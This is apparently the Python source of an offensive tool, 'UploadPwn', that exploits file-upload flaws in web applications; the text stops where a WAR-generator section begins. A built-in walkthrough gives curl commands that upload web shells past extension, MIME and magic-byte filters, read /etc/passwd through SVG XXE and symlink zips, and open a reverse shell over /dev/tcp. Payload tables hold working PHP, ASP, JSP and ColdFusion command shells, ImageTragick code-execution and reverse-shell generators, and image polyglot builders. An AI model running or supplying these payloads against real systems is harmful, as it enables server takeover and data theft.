#!/usr/bin/env python3
"""
UploadPwn v5.0 — Universal File Upload Exploitation Framework created by @mahdiesta
python3 uploadpwn.py -t http://ip:port? --smart --interactive
Like nmap for upload vulns. No AI, no fluff — pure exploitation engine.
"""

import requests, sys, time, base64, threading, argparse, os, re, json, zlib
import struct, hashlib, io, zipfile, socket, ssl, string, random, copy
from urllib.parse import quote, urljoin, urlparse, unquote
from datetime import datetime
from pathlib import Path
from concurrent.futures import ThreadPoolExecutor, as_completed

try:
    from selenium import webdriver
    from selenium.webdriver.common.by import By
    from selenium.webdriver.support.ui import WebDriverWait
    from selenium.webdriver.support import expected_conditions as EC
    SELENIUM_OK = True
except ImportError:
    SELENIUM_OK = False

try:
    from bs4 import BeautifulSoup
    BS4_OK = True
except ImportError:
    BS4_OK = False

__version__ = "6.0.0"

# ═══════════════════════════════════════════════════════════════════════════════
#  ANSI + OUTPUT ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

R = "\033[91m"; G = "\033[92m"; Y = "\033[93m"; B = "\033[94m"
M = "\033[95m"; C = "\033[96m"; W = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"

# Verbosity: 0=quiet, 1=normal, 2=verbose, 3=debug
VERBOSITY = 1

def p(color, tag, msg, min_verb=1):
    if VERBOSITY >= min_verb:
        print(f"{color}{BOLD}[{tag}]{W} {msg}")

def ok(m, v=1):    p(G, "✓", m, v)
def fail(m, v=1):  p(R, "✗", m, v)
def info(m, v=1):  p(B, "*", m, v)
def warn(m, v=1):  p(Y, "!", m, v)
def pwn(m):        p(M, "!!!", m, 0)
def debug(m):      p(DIM, "DBG", m, 3)
def vuln(m):       p(R, "VULN", m, 0)

def progress(current, total, prefix="", width=40):
    if VERBOSITY < 1:
        return
    pct = current / total if total else 0
    filled = int(width * pct)
    bar = f"{'█' * filled}{'░' * (width - filled)}"
    print(f"\r  {DIM}{prefix} [{bar}] {current}/{total} ({pct*100:.0f}%){W}", end="", flush=True)
    if current >= total:
        print()

BANNER = f"""{C}{BOLD}
 ██╗   ██╗██████╗ ██╗      ██████╗  █████╗ ██████╗ ██████╗ ██╗    ██╗███╗   ██╗
 ██║   ██║██╔══██╗██║     ██╔═══██╗██╔══██╗██╔══██╗██╔══██╗██║    ██║████╗  ██║
 ██║   ██║██████╔╝██║     ██║   ██║███████║██║  ██║██████╔╝██║ █╗ ██║██╔██╗ ██║
 ██║   ██║██╔═══╝ ██║     ██║   ██║██╔══██║██║  ██║██╔═══╝ ██║███╗██║██║╚██╗██║
 ╚██████╔╝██║     ███████╗╚██████╔╝██║  ██║██████╔╝██║     ╚███╔███╔╝██║ ╚████║
  ╚═════╝ ╚═╝     ╚══════╝ ╚═════╝ ╚═╝  ╚═╝╚═════╝ ╚═╝      ╚══╝╚══╝ ╚═╝  ╚═══╝
                                                                    v{__version__}{W}
{DIM} Universal File Upload Exploitation Framework v{__version__} — Threaded + Smart Mode{W}
"""


# ═══════════════════════════════════════════════════════════════════════════════
#  WALKTHROUGH — Step-by-step attack methodology with one-liners
# ═══════════════════════════════════════════════════════════════════════════════

def print_walkthrough(target="http://TARGET", endpoint="/upload.php",
                      field="uploadFile"):
    """Print a complete step-by-step upload attack walkthrough with one-liners."""
    t = target
    e = endpoint
    f = field

    print(f"""
{C}{BOLD}{'═' * 72}
  UPLOADPWN — COMPLETE FILE UPLOAD ATTACK WALKTHROUGH
{'═' * 72}{W}

{Y}{BOLD}PHASE 1: RECONNAISSANCE{W}
{'─' * 72}

  {B}Step 1.1{W} — Fingerprint the server
  {G}curl -sI {t} | grep -iE 'server|x-powered|x-asp'{W}

  {B}Step 1.2{W} — Discover upload forms automatically
  {G}uploadpwn -t {t} --discover{W}

  {B}Step 1.3{W} — Enumerate upload directories
  {G}uploadpwn -t {t} --dir-enum{W}
  {DIM}# Or with custom wordlist:{W}
  {G}uploadpwn -t {t} --dir-enum --wordlist /usr/share/seclists/Discovery/Web-Content/common.txt{W}

  {B}Step 1.4{W} — Probe for active filters
  {G}uploadpwn -t {t} -e {e} --field {f}{W}
  {DIM}# This automatically fingerprints: extension blacklist/whitelist,
  # content-type filter, MIME magic filter, size limit, SVG support{W}

  {B}Step 1.5{W} — Error-based path disclosure
  {G}uploadpwn -t {t} -e {e} --error-disclose{W}
  {DIM}# Sends malformed filenames (CON.jpg, 256-char name, null bytes)
  # to trigger error messages that leak server paths{W}

{Y}{BOLD}PHASE 2: CLIENT-SIDE BYPASS{W}
{'─' * 72}

  {B}Step 2.1{W} — Direct POST (bypasses all JS validation)
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;type=image/jpeg'{W}
  {DIM}# uploadpwn sends requests directly — client-side bypass is automatic{W}

  {B}Step 2.2{W} — Burp: Intercept & change filename
  {DIM}# 1. Upload legitimate image through browser
  # 2. Intercept in Burp, change filename to shell.php
  # 3. Forward the modified request{W}

{Y}{BOLD}PHASE 3: EXTENSION BYPASS{W}
{'─' * 72}

  {B}Step 3.1{W} — PHP alternative extensions
  {G}for ext in php php3 php4 php5 php7 php8 phtml phar pht pgif; do
    curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.'$ext';type=image/jpeg'
  done{W}

  {B}Step 3.2{W} — Case variation
  {G}for ext in PHP Php pHp phP PHp PhP pHP; do
    curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.'$ext';type=image/jpeg'
  done{W}

  {B}Step 3.3{W} — Double extension (reverse)
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php.jpg;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.jpg.php;type=image/jpeg'{W}

  {B}Step 3.4{W} — Null byte injection
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php%00.jpg;type=image/jpeg'{W}

  {B}Step 3.5{W} — Double URL-encoded null byte
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php%2500.jpg;type=image/jpeg'{W}

  {B}Step 3.6{W} — Trailing characters
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php.;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php%20;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php....;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php/;type=image/jpeg'{W}

  {B}Step 3.7{W} — NTFS Alternate Data Stream (IIS/Windows)
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.aspx::$DATA;type=image/jpeg'{W}

  {B}Step 3.8{W} — IIS semicolon trick
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.aspx;filename=shell.aspx;.jpg;type=image/jpeg'{W}
  {G}uploadpwn -t {t} -e {e} --iis-semicolon{W}

  {B}Step 3.9{W} — Full automated matrix (ALL combinations)
  {G}uploadpwn -t {t} -e {e} --matrix{W}

{Y}{BOLD}PHASE 4: CONTENT-TYPE & MIME BYPASS{W}
{'─' * 72}

  {B}Step 4.1{W} — Spoof Content-Type header
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;type=image/gif'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;type=image/png'{W}

  {B}Step 4.2{W} — GIF magic bytes + PHP
  {G}printf 'GIF89a;\\n<?php system($_GET["cmd"]); ?>' > shell.gif.php
  curl -s -X POST '{t}{e}' -F '{f}=@shell.gif.php;type=image/gif'{W}

  {B}Step 4.3{W} — PNG magic bytes + PHP
  {G}printf '\\x89PNG\\r\\n\\x1a\\n<?php system($_GET["cmd"]); ?>' > shell.png.php
  curl -s -X POST '{t}{e}' -F '{f}=@shell.png.php;type=image/png'{W}

  {B}Step 4.4{W} — JPEG magic bytes + PHP
  {G}printf '\\xff\\xd8\\xff\\xe0<?php system($_GET["cmd"]); ?>' > shell.jpg.php
  curl -s -X POST '{t}{e}' -F '{f}=@shell.jpg.php;type=image/jpeg'{W}

  {B}Step 4.5{W} — Real PNG polyglot (passes getimagesize/finfo)
  {G}uploadpwn -t {t} -e {e} --polyglot{W}
  {DIM}# Generates structurally valid PNG/JPEG/GIF with PHP in metadata{W}

{Y}{BOLD}PHASE 5: CONFIG FILE OVERWRITE{W}
{'─' * 72}

  {B}Step 5.1{W} — .htaccess (Apache) — make .jpg execute PHP
  {G}printf 'AddType application/x-httpd-php .jpg .png .gif' > .htaccess
  curl -s -X POST '{t}{e}' -F '{f}=@.htaccess;type=text/plain'
  # Then upload shell with .jpg extension
  curl -s -X POST '{t}{e}' -F '{f}=@shell.jpg;type=image/jpeg'{W}
  {G}uploadpwn -t {t} -e {e} --htaccess{W}

  {B}Step 5.2{W} — web.config (IIS) — ASP execution
  {G}uploadpwn -t {t} -e {e} --webconfig{W}

{Y}{BOLD}PHASE 6: SVG XXE / XSS / SSRF{W}
{'─' * 72}

  {B}Step 6.1{W} — SVG XXE file read (fastest CTF path)
  {G}uploadpwn -t {t} -e {e} --svg-read /flag.txt{W}
  {DIM}# One-liner:{W}
  {G}cat <<'EOF' > xxe.svg
<?xml version="1.0"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>
EOF
  curl -s -X POST '{t}{e}' -F '{f}=@xxe.svg;type=image/svg+xml'{W}

  {B}Step 6.2{W} — SVG XXE read PHP source (find upload dir)
  {G}uploadpwn -t {t} -e {e} --svg-src upload.php{W}

  {B}Step 6.3{W} — SVG XSS
  {G}uploadpwn -t {t} -e {e} --svg-xss{W}

{Y}{BOLD}PHASE 7: ARCHIVE ATTACKS{W}
{'─' * 72}

  {B}Step 7.1{W} — Zip Slip (path traversal in zip)
  {G}uploadpwn -t {t} -e {e} --zip{W}
  {DIM}# Creates zip with ../../../var/www/html/shell.php inside{W}

  {B}Step 7.2{W} — Symlink Zip (arbitrary file read)
  {G}uploadpwn -t {t} -e {e} --symlink-zip /etc/passwd{W}
  {DIM}# One-liner (manual):{W}
  {G}ln -s /etc/passwd link.txt && zip --symlinks evil.zip link.txt
  curl -s -X POST '{t}{e}' -F '{f}=@evil.zip;type=application/zip'{W}

  {B}Step 7.3{W} — WAR deployment (Tomcat/JBoss)
  {G}uploadpwn -t {t} -e {e} --war{W}

{Y}{BOLD}PHASE 8: IMAGETRAGICK (CVE-2016-3714){W}
{'─' * 72}

  {B}Step 8.1{W} — Command injection via MVG
  {G}uploadpwn -t {t} -e {e} --imagetragick{W}

  {B}Step 8.2{W} — File read via label:@
  {G}uploadpwn -t {t} -e {e} --imagetragick-read /etc/passwd{W}

  {B}Step 8.3{W} — Reverse shell
  {G}uploadpwn -t {t} -e {e} --imagetragick-revshell 10.10.14.1:4444{W}

{Y}{BOLD}PHASE 9: ADVANCED BYPASS TECHNIQUES{W}
{'─' * 72}

  {B}Step 9.1{W} — Raw null byte in multipart header
  {G}uploadpwn -t {t} -e {e} --raw-null{W}
  {DIM}# Sends actual \\x00 byte (not %00) in Content-Disposition filename{W}

  {B}Step 9.2{W} — Chunked transfer encoding bypass
  {G}uploadpwn -t {t} -e {e} --chunked{W}
  {DIM}# Bypasses Content-Length based size filters{W}

  {B}Step 9.3{W} — Multipart boundary manipulation
  {G}uploadpwn -t {t} -e {e} --boundary{W}
  {DIM}# Double Content-Disposition, extra MIME parts to confuse WAFs{W}

  {B}Step 9.4{W} — LFI chaining (upload dir not web-accessible)
  {G}uploadpwn -t {t} -e {e} --lfi{W}
  {DIM}# Uploads shell, then tries ?file=../uploads/shell.php on every page{W}

{Y}{BOLD}PHASE 10: RACE CONDITION{W}
{'─' * 72}

  {B}Step 10.1{W} — Upload-then-access race
  {G}uploadpwn -t {t} -e {e} --race{W}
  {DIM}# Rapid upload+access threads. Wins if server validates then deletes.{W}

  {DIM}# Manual approach (two terminals):{W}
  {G}# Terminal 1: while true; do curl -s '{t}{e}' -F '{f}=@shell.php'; done
  # Terminal 2: while true; do curl -s '{t}/uploads/shell.php?cmd=id'; done{W}

{Y}{BOLD}PHASE 11: POST-EXPLOITATION{W}
{'─' * 72}

  {B}Step 11.1{W} — Interactive webshell
  {G}uploadpwn -t {t} --all --interactive{W}
  {DIM}# Built-in commands: !loot, !flag, !revshell, !download, !persist{W}

  {B}Step 11.2{W} — Quick flag grab
  {G}curl '{t}/uploads/shell.php?cmd=cat+/flag.txt'{W}

  {B}Step 11.3{W} — System enumeration
  {G}curl '{t}/uploads/shell.php?cmd=id;whoami;uname+-a;ip+a'{W}

  {B}Step 11.4{W} — Upgrade to reverse shell
  {G}curl '{t}/uploads/shell.php?cmd=bash+-c+"bash+-i+>%2526+/dev/tcp/LHOST/LPORT+0>%25261"'{W}

{Y}{BOLD}NEW: CHARACTER INJECTION BYPASS{W}
{'─' * 72}

  {B}Step 12.1{W} — Full character injection scan
  {G}uploadpwn -t {t} -e {e} --char-inject{W}
  {DIM}# Tests all permutations of %20, %0a, %00, %0d0a, /, .\\, ., ..., :
  # injected in 4 positions across PHP and image extensions
  # Example bypasses: shell.php%00.jpg, shell.jpg%0a.php, shell.php:.jpg{W}

  {B}Step 12.2{W} — Manual character injection (curl)
  {G}curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php%00.jpg;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php%0a.jpg;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php%0d%0a.jpg;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.jpg%00.php;type=image/jpeg'
  curl -s -X POST '{t}{e}' -F '{f}=@shell.php;filename=shell.php:.jpg;type=image/jpeg'{W}

{Y}{BOLD}NEW: SMART MODE — AUTO-PICK BEST ATTACKS{W}
{'─' * 72}

  {G}uploadpwn -t {t} --smart --interactive{W}
  {DIM}# Probes filters first, then auto-selects the attack chain with
  # the highest chance of success. Skips attacks that can't work.
  # Much faster than --all because it doesn't waste time on dead ends.{W}

  {DIM}# With auth:{W}
  {G}uploadpwn -t {t} --login /login.php --user admin --pass admin --smart{W}

{Y}{BOLD}THE NUCLEAR OPTION — RUN EVERYTHING{W}
{'─' * 72}

  {G}uploadpwn -t {t} --all --interactive -vv{W}
  {DIM}# Runs every module: fingerprint → error disclosure → dir enum →
  # SVG XXE → .htaccess → web.config → char injection → polyglots →
  # raw null → chunked → boundary → IIS → WAR → zip → symlink →
  # imagetragick → race condition → LFI → full matrix → shell{W}

  {DIM}# Smart mode (recommended — faster + smarter):{W}
  {G}uploadpwn -t {t} --smart --interactive -v{W}

  {DIM}# With auth:{W}
  {G}uploadpwn -t {t} --login /login.php --user admin --pass admin \\
    --upload-page /profile --all --interactive -vv{W}

  {DIM}# Through Burp proxy:{W}
  {G}uploadpwn -t {t} --all --proxy http://127.0.0.1:8080 --interactive{W}

{C}{BOLD}{'═' * 72}{W}
""")


# ═══════════════════════════════════════════════════════════════════════════════
#  CONSTANTS
# ═══════════════════════════════════════════════════════════════════════════════

# -- PHP extensions (comprehensive) --
PHP_EXTS = [
    ".php", ".php3", ".php4", ".php5", ".php7", ".php8",
    ".phtml", ".phar", ".phps", ".pht", ".pgif", ".inc", ".module",
    ".PHP", ".Php", ".pHp", ".phP", ".PHp", ".PhP", ".pHP", ".PHp3",
    ".pHtMl", ".PHTML", ".PHAR",
]

# -- ASP/ASPX extensions --
ASP_EXTS = [
    ".asp", ".aspx", ".ashx", ".asmx", ".ascx", ".cshtml", ".vbhtml",
    ".ASP", ".ASPX", ".Asp", ".Aspx",
]

# -- JSP extensions (comprehensive including missing ones) --
JSP_EXTS = [
    ".jsp", ".jspx", ".jsw", ".jsv", ".jtml", ".jhtml",
    ".JSP", ".JSPX", ".Jsp",
]

# -- ColdFusion extensions (was completely missing) --
CF_EXTS = [".cfm", ".cfml", ".cfc", ".dbm", ".CFM", ".CFML"]

# -- Node/Python/Ruby/Perl --
OTHER_EXTS = [
    ".js", ".mjs", ".py", ".rb", ".pl", ".cgi", ".sh", ".bash",
    ".shtml", ".shtm", ".stm", ".xhtml",
]

# -- Image extensions for double-extension tricks --
IMG_EXTS = [".jpg", ".jpeg", ".png", ".gif", ".webp", ".bmp", ".svg", ".ico", ".tiff"]

# -- Allowed archives --
ARCHIVE_EXTS = [".zip", ".tar", ".gz", ".tar.gz", ".war", ".jar", ".rar", ".7z"]

# -- Content-Type values --
CT_IMAGE = [
    "image/jpeg", "image/jpg", "image/png", "image/gif", "image/webp",
    "image/svg+xml", "image/bmp", "image/tiff", "image/x-icon",
]
CT_MISC = [
    "application/octet-stream", "text/plain", "multipart/form-data",
    "application/x-php", "text/html", "application/pdf",
    "application/x-httpd-php",
]
CT_ARCHIVE = [
    "application/zip", "application/java-archive",
    "application/x-tar", "application/gzip",
    "application/x-war-archive",
]

# -- Injection characters for filename manipulation --
INJECT_CHARS = [
    "%20", "%0a", "%00", "%0d%0a", "/", ".\\", " ", ".",
    "...", "::", "::$DATA",
]

# -- Default shell directories to probe --
DEFAULT_SHELL_DIRS = [
    "/uploads/", "/upload/", "/files/", "/images/", "/media/",
    "/tmp/", "/assets/uploads/", "/storage/", "/public/uploads/",
    "/avatars/", "/attachments/", "/static/", "/data/", "/userfiles/",
    "/profile_images/", "/content/", "/documents/", "/img/",
    "/wp-content/uploads/", "/sites/default/files/",
    "/app/uploads/", "/var/uploads/", "/public/images/",
    "/resources/", "/assets/images/", "/user/", "/photos/",
]

# -- LFI parameter names to try --
LFI_PARAMS = [
    "file", "page", "include", "path", "dir", "document", "folder",
    "root", "pg", "style", "pdf", "template", "php_path", "doc",
    "img", "filename", "url", "lang", "language", "site", "read",
    "content", "download", "cat", "action", "board", "date",
    "detail", "item", "name", "view", "load", "fetch",
]

# -- Windows reserved device names --
WIN_RESERVED = ["CON", "PRN", "AUX", "NUL", "COM1", "COM2", "COM3",
                "COM4", "LPT1", "LPT2", "LPT3", "CLOCK$"]

# -- Common wordlist paths --
WORDLIST_PATHS = [
    "/usr/share/wordlists/dirb/common.txt",
    "/usr/share/wordlists/dirbuster/directory-list-2.3-small.txt",
    "/usr/share/seclists/Discovery/Web-Content/common.txt",
    "/usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt",
]

# -- User-Agent rotation --
USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
]


# ═══════════════════════════════════════════════════════════════════════════════
#  PAYLOAD GENERATORS
# ═══════════════════════════════════════════════════════════════════════════════

# -- PHP shells --
SHELLS_PHP = {
    "system":     b"<?php system($_GET['cmd']); ?>",
    "tiny":       b"<?=`$_GET[0]`?>",
    "passthru":   b"<?php passthru($_GET['cmd']); ?>",
    "exec":       b"<?php echo exec($_GET['cmd']); ?>",
    "popen":      b"<?php $h=popen($_GET['cmd'],'r');while(!feof($h))echo fgets($h);pclose($h);?>",
    "shell_exec": b"<?php echo shell_exec($_GET['cmd']); ?>",
    "proc_open":  b"<?php $d=array(0=>array('pipe','r'),1=>array('pipe','w'),2=>array('pipe','w'));$p=proc_open($_GET['cmd'],$d,$pipes);echo stream_get_contents($pipes[1]);?>",
    "preg":       b"<?php preg_replace('/.*/e',$_GET['cmd'],'');?>",  # PHP <7
    "assert":     b"<?php @assert($_GET['cmd']);?>",                    # PHP <7.2
}

# -- PHP shells with magic bytes prepended --
SHELLS_PHP_MAGIC = {
    "gif_system":   b"GIF89a;\n<?php system($_GET['cmd']); ?>",
    "gif_tiny":     b"GIF89a;\n<?=`$_GET[0]`?>",
    "gif_popen":    b"GIF89a;\n<?php $h=popen($_GET['cmd'],'r');while(!feof($h))echo fgets($h);pclose($h);?>",
    "png_system":   b"\x89PNG\r\n\x1a\n<?php system($_GET['cmd']); ?>",
    "png_tiny":     b"\x89PNG\r\n\x1a\n<?=`$_GET[0]`?>",
    "jpeg_system":  b"\xff\xd8\xff\xe0<?php system($_GET['cmd']); ?>",
    "jpeg_tiny":    b"\xff\xd8\xff\xe0<?=`$_GET[0]`?>",
    "pdf_system":   b"%PDF-1.4\n<?php system($_GET['cmd']); ?>",
    "bmp_system":   b"BM<?php system($_GET['cmd']); ?>",
}

# -- ASP/ASPX shells --
SHELLS_ASP = {
    "asp_cmd": b'<%Response.Write(CreateObject("WScript.Shell").Exec("cmd /c "&Request("cmd")).StdOut.ReadAll())%>',
    "aspx_cmd": b'<%@ Page Language="C#"%><%System.Diagnostics.Process p=new System.Diagnostics.Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["cmd"];p.StartInfo.UseShellExecute=false;p.StartInfo.RedirectStandardOutput=true;p.Start();Response.Write(p.StandardOutput.ReadToEnd());%>',
    "aspx_eval": b'<%@ Page Language="C#"%><%@ Import Namespace="System.Diagnostics"%><%Response.Write(Process.Start(new ProcessStartInfo("cmd","/c "+Request["cmd"]){UseShellExecute=false,RedirectStandardOutput=true}).StandardOutput.ReadToEnd());%>',
}

# -- JSP shells --
SHELLS_JSP = {
    "jsp_runtime": b'<%Runtime r=Runtime.getRuntime();Process p=r.exec(request.getParameter("cmd"));java.io.InputStream is=p.getInputStream();java.util.Scanner s=new java.util.Scanner(is).useDelimiter("\\\\A");out.println(s.hasNext()?s.next():"");%>',
    "jsp_processbuilder": b'<%ProcessBuilder pb=new ProcessBuilder(request.getParameter("cmd").split(" "));pb.redirectErrorStream(true);Process p=pb.start();java.io.InputStream is=p.getInputStream();java.util.Scanner s=new java.util.Scanner(is).useDelimiter("\\\\A");out.println(s.hasNext()?s.next():"");%>',
}

# -- ColdFusion shells --
SHELLS_CF = {
    "cfm_exec": b'<cfexecute name="cmd.exe" arguments="/c #URL.cmd#" timeout="5" variable="output"><cfoutput>#output#</cfoutput>',
    "cfm_exec_linux": b'<cfexecute name="/bin/bash" arguments="-c #URL.cmd#" timeout="5" variable="output"><cfoutput>#output#</cfoutput>',
}

# -- SVG payloads --
def svg_xxe_file(path):
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file://{path}"> ]>
<svg xmlns="http://www.w3.org/2000/svg" version="1.1" width="1" height="1">
  <text x="0" y="20">&xxe;</text></svg>""".encode()

def svg_xxe_b64(path):
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource={path}"> ]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text x="0" y="20">&xxe;</text></svg>""".encode()

def svg_xxe_expect(cmd):
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "expect://{cmd}"> ]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text x="0" y="20">&xxe;</text></svg>""".encode()

SVG_XSS = b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"><circle r="50"/></svg>'

def svg_ssrf(url):
    return f'<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY x SYSTEM "{url}">]><svg xmlns="http://www.w3.org/2000/svg"><text>&x;</text></svg>'.encode()

# -- .htaccess payloads --
HTACCESS_PAYLOADS = [
    b"AddType application/x-httpd-php .jpg .jpeg .png .gif .svg .xml .xxx .txt\n",
    b"AddHandler application/x-httpd-php .jpg .jpeg .png .gif\n",
    b'<FilesMatch ".">\nSetHandler application/x-httpd-php\n</FilesMatch>\n',
    b"Options +ExecCGI\nAddHandler php-script .jpg .png .gif\n",
    b"AddHandler php5-script .jpg\nAddHandler php7-script .jpg\n",
    # php-fpm variant
    b'<FilesMatch ".*">\nSetHandler "proxy:unix:/run/php/php-fpm.sock|fcgi://localhost"\n</FilesMatch>\n',
]

# -- web.config payload --
WEBCONFIG = b"""<?xml version="1.0" encoding="UTF-8"?>
<configuration><system.webServer><handlers accessPolicy="Read, Script, Write">
<add name="wc" path="*.config" verb="*" modules="IsapiModule"
scriptProcessor="%windir%\\system32\\inetsrv\\asp.dll"
resourceType="Unspecified" requireAccess="Write" preCondition="bitness64"/>
</handlers><security><requestFiltering><fileExtensions>
<remove fileExtension=".config"/></fileExtensions></requestFiltering>
</security></system.webServer></configuration>
<!--<%Response.Write(CreateObject("WScript.Shell").Exec("cmd /c "&Request("cmd")).StdOut.ReadAll())%>-->"""

# -- ImageTragick payloads --
def imagetragick_rce(cmd):
    return f"""push graphic-context
viewbox 0 0 640 480
fill 'url(https://127.0.0.1/oops.jpg"|{cmd}")'
pop graphic-context""".encode()

def imagetragick_label_read(filepath):
    return f"""push graphic-context
viewbox 0 0 640 480
image over 0,0 0,0 'label:@{filepath}'
pop graphic-context""".encode()

def imagetragick_revshell(ip, port):
    cmd = f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"
    return imagetragick_rce(cmd)

def imagetragick_ephemeral_read(filepath):
    """MSL variant for reading files via ImageMagick."""
    return f"""<?xml version="1.0" encoding="UTF-8"?>
<image>
<read filename="{filepath}"/>
<write filename="/tmp/uploadpwn_out.txt"/>
</image>""".encode()


# ═══════════════════════════════════════════════════════════════════════════════
#  PNG IDAT CHUNK POLYGLOT — Real valid PNG with PHP in IDAT
# ═══════════════════════════════════════════════════════════════════════════════

def _png_chunk(chunk_type, data):
    """Build a proper PNG chunk with CRC."""
    chunk = chunk_type + data
    return struct.pack(">I", len(data)) + chunk + struct.pack(">I", zlib.crc32(chunk) & 0xFFFFFFFF)

def make_png_idat_polyglot(php_code=b"<?=`$_GET[0]`?>"):
    """
    Create a structurally valid PNG with PHP code embedded in the IDAT chunk.
    This passes real image validators (getimagesize, finfo, etc).
    The PHP code is embedded inside a valid zlib stream within IDAT.
    """
    # PNG signature
    sig = b"\x89PNG\r\n\x1a\n"

    # IHDR: 1x1 pixel, 8-bit RGB
    width = struct.pack(">I", 32)
    height = struct.pack(">I", 32)
    ihdr_data = width + height + b"\x08\x02\x00\x00\x00"  # 8bit RGB, deflate, filter none, no interlace
    ihdr = _png_chunk(b"IHDR", ihdr_data)

    # Build raw image data: 32 rows, each starting with filter byte 0
    # We embed PHP in the raw pixel data as comment-safe bytes
    raw_rows = b""
    php_padded = php_code + b"\x00" * (32 * 3 - len(php_code)) if len(php_code) < 32 * 3 else php_code[:32*3]
    for y in range(32):
        raw_rows += b"\x00"  # filter byte: None
        if y == 0:
            raw_rows += php_padded[:32*3]
        else:
            raw_rows += b"\x00" * (32 * 3)

    # Compress with zlib for IDAT
    compressed = zlib.compress(raw_rows)
    idat = _png_chunk(b"IDAT", compressed)

    # tEXt chunk with PHP payload as comment (some parsers expose this)
    text_data = b"Comment\x00" + php_code
    text = _png_chunk(b"tEXt", text_data)

    # IEND
    iend = _png_chunk(b"IEND", b"")

    return sig + ihdr + text + idat + iend


def make_png_idat_raw_polyglot(php_code=b"<?=`$_GET[0]`?>"):
    """
    Alternative: Create PNG where the PHP code survives recompression.
    Uses a technique where PHP is embedded in pixel values that compress
    to include the PHP code in the deflated stream.
    """
    # For maximum compatibility, we create a valid PNG with PHP in a tEXt chunk
    # AND prepended after IEND (some servers serve raw file content)
    base = make_png_idat_polyglot(php_code)
    return base + b"\n" + php_code


# ═══════════════════════════════════════════════════════════════════════════════
#  JPEG POLYGLOT
# ═══════════════════════════════════════════════════════════════════════════════

def make_jpeg_polyglot(php_code=b"<?=`$_GET[0]`?>"):
    """Create a valid JPEG with PHP in EXIF comment that passes validators."""
    # SOI
    data = b"\xff\xd8"
    # APP0 JFIF marker
    app0 = b"\xff\xe0"
    jfif = b"JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
    data += app0 + struct.pack(">H", len(jfif) + 2) + jfif
    # COM (comment) marker with PHP payload
    com = b"\xff\xfe"
    data += com + struct.pack(">H", len(php_code) + 2) + php_code
    # Minimal SOS + image data + EOI
    # DQT (quantization table)
    dqt = b"\xff\xdb\x00\x43\x00" + bytes(range(64))
    data += dqt
    # SOF0 (Start of Frame, baseline, 1x1, 1 component)
    sof = b"\xff\xc0\x00\x0b\x08\x00\x01\x00\x01\x01\x01\x11\x00"
    data += sof
    # DHT (Huffman table - minimal)
    dht = b"\xff\xc4\x00\x1f\x00\x00\x01\x05\x01\x01\x01\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b"
    data += dht
    # SOS
    sos = b"\xff\xda\x00\x08\x01\x01\x00\x00\x3f\x00\x7b\x40"
    data += sos
    # EOI
    data += b"\xff\xd9"
    return data


# ═══════════════════════════════════════════════════════════════════════════════
#  GIF POLYGLOT
# ═══════════════════════════════════════════════════════════════════════════════

def make_gif_polyglot(php_code=b"<?=`$_GET[0]`?>"):
    """Create a valid GIF89a with PHP in comment extension."""
    data = b"GIF89a"
    # Logical screen descriptor: 1x1, no GCT
    data += b"\x01\x00\x01\x00\x00\x00\x00"
    # Comment extension with PHP
    data += b"\x21\xfe"  # comment extension
    # Split PHP into 255-byte sub-blocks
    code = php_code
    while code:
        block = code[:255]
        data += bytes([len(block)]) + block
        code = code[255:]
    data += b"\x00"  # block terminator
    # Minimal image data
    data += b"\x2c\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02\x44\x01\x00"
    # Trailer
    data += b"\x3b"
    return data


# ═══════════════════════════════════════════════════════════════════════════════
#  WAR FILE GENERATOR
